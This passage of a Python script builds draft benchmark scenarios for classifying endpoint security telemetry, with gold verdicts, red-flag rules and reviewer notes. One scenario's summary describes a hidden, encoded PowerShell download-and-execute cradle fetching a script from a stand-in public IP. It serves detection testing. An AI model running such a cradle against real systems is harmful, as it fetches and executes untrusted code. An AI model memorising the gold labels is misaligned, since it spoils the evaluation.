assert rf5 == {f"{ds}:2": ["RF1_download_cradle", "RF2_hidden_window"],
               f"{ds}:3": ["RF4_public_destination_after_encoded_or_download_command"],
               f"{ds}:4": ["RF5_script_or_executable_written_to_user_writable_path"]}, rf5
assert proc_key(U[f"{ds}:2"]) == proc_key(U[f"{ds}:3"]) and ts(U[f"{ds}:3"]["timestamp"]) - ts(U[f"{ds}:2"]["timestamp"]) <= timedelta(seconds=60)
assert change_applies(U[f"{ds}:1"], U[f"{ds}:2"])[0] and "network_endpoints" not in U[f"{ds}:1"]["metadata"]   # scope unspecified
S.append({
    "draft_id": ds, "title": "Change-approved SCCM rollout, but the script is fetched from a public IP in a hidden window",
    "gold": {"verdict": "conflicting", "compromise_assessment": "undetermined", "triage_priority": "critical"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"],
         "summary": "CcmExec -> powershell -WindowStyle Hidden -EncodedCommand (decodes to IEX DownloadString http://198.51.100.23/inv.ps1)",
         "expected_labels": ["ingress_tool_transfer", "obfuscated_command"],
         "acceptable_labels": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
         "incorrect_labels_note": "sanctioned_admin_activity is wrong for this group (red flags present) and carries no weight"},
        {"group": "G2", "event_uids": [f"{ds}:3"], "summary": "powershell (PID 6602) -> 198.51.100.23:80 (public)",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour", "command_interpreter_execution"]},
        {"group": "G3", "event_uids": [f"{ds}:4"], "summary": r"powershell (PID 6602) writes C:\Users\Public\inv.ps1",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour"]}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
                         "facts": "approved CHG-2335, ws44 in scope, window covers 10:21, mechanism SCCM; no endpoint list (scope unspecified)"}],
    "expected_indicators": [
        {"id": "P2", "tier": "correlated_pattern", "anchor": "G1 (or G2/G3, same PID) labelled ingress_tool_transfer or obfuscated_command",
         "facts": "cradle in decoded command + connection from PID 6602 to the cradle's host within 2 s + concealment (encoded, hidden)"}],
    "expected_red_flags": {k: v for k, v in rf5.items()},
    "aggregation_path": "AGG-1.0: P2 established -> benign context present (approved change covers host/time; CcmExec = declared "
                        "mechanism) and NOT demonstrably inapplicable (the change lists no endpoints or content source) -> "
                        "V2 conflicting. Red flags block explanation (E3) and raise triage but do not by themselves make the "
                        "verdict malicious. TRIAGE-1.0 T1 critical (P2 + 4 red flags).",
    "reassessment": {
        "v0_gold": "malicious (rule 2: malicious evidence + red flag overrides benign context)",
        "v1_gold": "conflicting, triage critical",
        "why_not_malicious": ("nothing in the scenario shows the activity is unauthorised: the change covers this host and time, "
                              "the mechanism matches, the fetched file name 'inv.ps1' is consistent with an 'inventory script', "
                              "and there is no TI match, no evidence about who controls 198.51.100.23 and no observed "
                              "post-download behaviour. 'Legitimate SCCM does not fetch from public IPs with IEX' is a base-rate "
                              "argument, not evidence present in the data; using it would make red flags independently "
                              "conclusive, which this revision forbids without a documented scenario-level justification."),
        "why_not_insufficient": ("the malicious side is established, not merely suspicious: a corroborated download-and-execute "
                                 "pattern with concealment (P2) on three separate events. The benign side is also concrete. "
                                 "Two established, incompatible explanations is the definition of conflicting."),
        "why_not_benign": "red flags RF1/RF2/RF4/RF5 block the explanation of the PowerShell activity by the change (E3)",
        "label_is_not_easier": ("conflicting is not an easier target: under AGG-1.0 it requires the model to supply a supported "
                                "malicious-indicative label on PID 6602 (otherwise insufficient_evidence); a C0 model that "
                                "over-trusts the change answers benign and one that ignores it answers malicious - both errors. "
                                "Malicious-class FNR is unaffected because this scenario is no longer gold-malicious; the "
                                "held-out set must therefore contain other malicious scenarios with inapplicable context.")},
    "evidence_for_gold": [
        {"claim": "established download-and-execute with concealment", "refs": [f"{ds}:2", f"{ds}:3"], "check": "P2 facts"},
        {"claim": "staging into a user-writable path", "refs": [f"{ds}:4"], "check": "RF5"},
        {"claim": "approved change covering host, time and mechanism", "refs": [f"{ds}:1", f"{ds}:2"], "check": "E1, E2"},
        {"claim": "the change does not specify a content source, so it neither covers nor excludes the public fetch",
         "refs": [f"{ds}:1"], "check": "no network_endpoints field"}],
    "evidence_against_gold": ["malicious: SCCM abuse or a tampered package is a known technique and would look like this",
                              "benign: an administrator may have published the inventory script on an organisation-owned "
                              "public web server"],
    "what_would_change_the_verdict": [
        "TI match on 198.51.100.23, or the change listing an internal content source (scope contradiction), or the host/time "
        "outside the change -> context inapplicable -> malicious",
        "the change listing 198.51.100.23 as the approved source and no other red flag -> RF4/RF5 remain -> still conflicting"],
    "label_sensitivity": "SENSITIVE: with no supported malicious-indicative label on PID 6602 groups, nothing establishes M "
                         "(red flags alone never do) -> insufficient_evidence (triage critical).",
    "unresolved_ambiguity": ["THE main policy decision: should P2 + red flags override a scope-unspecified approved change "
                             "(v0: malicious) or not (v1: conflicting)? Both are defensible; the choice must be made by the "
                             "reviewer before the freeze, not tuned on results."],
    "open_questions_for_reviewer": ["Malicious or conflicting? If malicious, which scenario evidence (not base rate) justifies it?"],
    "changes_from_v0": ["gold verdict malicious -> conflicting after reassessment (reasons recorded); triage critical",
                        "change record moved to a deterministic context record; structured 'mechanism' added; events unchanged",
                        "red flags recomputed deterministically and asserted (RF1, RF2, RF4, RF5)"],
    "events": evs})


def check_refs(s):
    uids = [e["event_uid"] for e in s["events"]]
    assert len(uids) == len(set(uids)), f"{s['draft_id']}: duplicate event uids"
    assert all(u.startswith(s["draft_id"] + ":") and e["dataset"] == s["draft_id"] for u, e in zip(uids, s["events"]))
    members = [u for g in s["telemetry_groups"] for u in g["event_uids"]] + [u for c in s["context_records"] for u in c["event_uids"]]
    assert sorted(members) == sorted(uids), f"{s['draft_id']}: groups/context records must partition the events"
    refs = [u for x in s["evidence_for_gold"] for u in x["refs"]] + list(s["expected_red_flags"])
    for k in ("contextual_features_not_red_flags",):
        refs += list(s.get(k, {}))
    bad = [r for r in refs if r not in set(uids)]
    assert not bad, f"{s['draft_id']}: evidence references not in this scenario: {bad}"
    for g in s["telemetry_groups"]:
        assert set(g["expected_labels"]) <= set(g["acceptable_labels"]), f"{s['draft_id']} {g['group']}: expected not acceptable"


for s in S:
    check_refs(s)
    s["content_sha256"] = hashlib.sha256(json.dumps({k: v for k, v in s.items() if k != "content_sha256"},
                                                    sort_keys=True).encode("utf-8")).hexdigest()

DOC = {"status": "DRAFT_FOR_INDEPENDENT_REVIEW", "revision": "v1", "supersedes": "qwen_roles_drafts_v0.json (kept unchanged)",
       "not_held_out_until": "reviewed and frozen with a recorded hash",
       "authored_by": "AI assistant (Claude), 2026-11-28", "use_restrictions": "never used for prompt, taxonomy or aggregation tuning",
       "policy_versions": {"aggregation": "AGG-1.0 (proposed)", "triage": "TRIAGE-1.0 (proposed)"},
       "schema": ("events are aegis.security.schemas.NormalizedEvent dicts; telemetry_groups are the classification units sent "
                  "to the model; context_records (change, threat intel, telemetry gap, endpoint reference) are evaluated "
                  "deterministically and never classified"),
       "address_convention": "RFC 5737 documentation ranges stand in for public internet addresses",
       "note_on_similarity": ("drafts 2 and 5 intentionally resemble dev items (SCCM benign, SCCM red flag) because the review asked "
                              "to retain those cases; hosts, commands, IPs and context differ"),
       "scenarios": S}
TEXT = json.dumps(DOC, indent=1, ensure_ascii=False) + "\n"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--check", action="store_true")
    ap.add_argument("--force", action="store_true")
    a = ap.parse_args()
    new = TEXT.encode("utf-8")
    old = OUT.read_bytes() if OUT.exists() else None
    if a.check:
        if old != new:
            sys.exit(f"CHECK FAILED: {OUT.name} differs from a fresh build (content was altered or the builder changed)")
        print("CHECK OK", OUT.name, "sha256:", hashlib.sha256(new).hexdigest()[:16])
        return
    if old is not None and old != new and not a.force:
        sys.exit(f"REFUSING: {OUT.name} exists with different content; review the diff and rerun with --force")
    OUT.write_bytes(new)
    assert json.loads(OUT.read_text(encoding="utf-8")) == json.loads(TEXT)
    print(OUT, "sha256:", hashlib.sha256(new).hexdigest()[:16], "scenarios:", len(S),
          "events:", sum(len(s["events"]) for s in S), "telemetry groups:", sum(len(s["telemetry_groups"]) for s in S),
          "context records:", sum(len(s["context_records"]) for s in S))


if __name__ == "__main__":
    main()
